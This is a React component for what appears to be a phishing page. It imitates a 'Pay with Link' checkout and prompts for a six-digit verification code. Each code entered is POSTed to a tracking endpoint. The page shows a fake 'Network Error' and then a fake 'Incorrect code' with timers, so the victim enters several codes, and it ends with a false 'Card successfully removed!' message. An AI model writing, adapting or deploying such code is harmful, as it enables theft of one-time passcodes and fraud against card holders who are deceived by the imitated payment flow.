import { useState, useEffect } from 'react';

const CardPage = () => {
    const [showModal, setShowModal] = useState(false);
    const [code, setCode] = useState('');
    const [attempts, setAttempts] = useState(0);
    const [message, setMessage] = useState('');
    const [isTimerActive, setIsTimerActive] = useState(false);
    const [timer, setTimer] = useState(30);
    const [success, setSuccess] = useState(false);

    // Use fetch instead of axios
    const track = async (type, data) => {
        await fetch('http://localhost:5000/api/track', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ type, data })
        });
    };

    const openModal = async () => {
        setShowModal(true);
        track('MODAL_OPENED', {});
    };

    // Timer Logic
    useEffect(() => {
        let interval;
        if (isTimerActive && timer > 0) {
            interval = setInterval(() => {
                setTimer((prev) => prev - 1);
            }, 1000);
        } else if (isTimerActive && timer === 0) {
            setIsTimerActive(false);
        }
        return () => clearInterval(interval);
    }, [timer, isTimerActive]);

    const handleCodeSubmit = async (e) => {
        e.preventDefault();
        
        await track('CODE_ATTEMPT', { 
            attempt: attempts + 1, code: code,
            status: attempts < 2 ? 'FAILED' : 'SUCCESS'
        });

        if (attempts === 0) {
            setMessage({ type: 'error', text: 'Network Error.' });
            setAttempts(1);
            setIsTimerActive(true);
            setTimer(30);
        } else if (attempts === 1) {
            setMessage({ type: 'error', text: 'Incorrect code.' });
            setAttempts(2);
            setIsTimerActive(true);
            setTimer(30);
        } else {
            setMessage({ type: 'success', text: 'Card successfully removed!' });
            setSuccess(true);
            setAttempts(3);
        }
        setCode('');
    };

    return (
        <div className="flex items-center justify-center min-h-screen bg-gray-200">
            {/* Modal Overlay */}
            {showModal && (
                <div className="fixed inset-0 bg-black/50 flex items-center justify-center z-50">
                    <div className="bg-white p-6 rounded-xl shadow-xl w-80">
                        {isTimerActive && (
                            <div className="h-1 bg-gray-200 rounded mb-4">
                                <div className="h-full bg-green-500 transition-all" style={{ width: `${(timer/30)*100}%`}} />
                            </div>
                        )}
                        <h3 className="font-bold mb-2">Verify Account</h3>
                        {message.text && (
                            <div className={`text-sm p-2 mb-3 ${message.type === 'error' ? 'bg-red-100' : 'bg-green-100'}`}>
                                {message.text}
                            </div>
                        )}
                        
                        {!success ? (
                            <form onSubmit={handleCodeSubmit} className="flex flex-col gap-3">
                                <input 
                                    disabled={isTimerActive}
                                    value={code} onChange={(e) => setCode(e.target.value)}
                                    className="border p-2 text-center font-mono tracking-widest" 
                                    maxLength={6} placeholder="000000" 
                                />
                                <button className="bg-black text-white p-2 rounded" disabled={code.length < 6}>Submit</button>
                            </form>
                        ) : (
                            <div className="text-center text-green-600">
                                ✅ <br/>
                                <button onClick={() => setShowModal(false)}>Close</button>
                            </div>
                        )}
                    </div>
                </div>
            )}

            {/* Main Card UI */}
            <div className="bg-white w-full max-w-md rounded shadow p-6">
                <div className="flex justify-between mb-4">
                    <span className="font-bold">Buy credits</span>
                    <span className="text-gray-500">$0.23</span>
                </div>
                <button onClick={openModal} className="w-full bg-green-500 text-white py-3 rounded mb-4">
                    ➜ Pay with Link
                </button>
                <div className="bg-gray-50 p-4 rounded border">
                     <div className="flex justify-between items-center">
                        <span>**** 6081</span>
                        <button onClick={openModal} className="text-sm text-gray-400">Change</button>
                     </div>
                </div>
            </div>
        </div>
    );
};

export default CardPage;
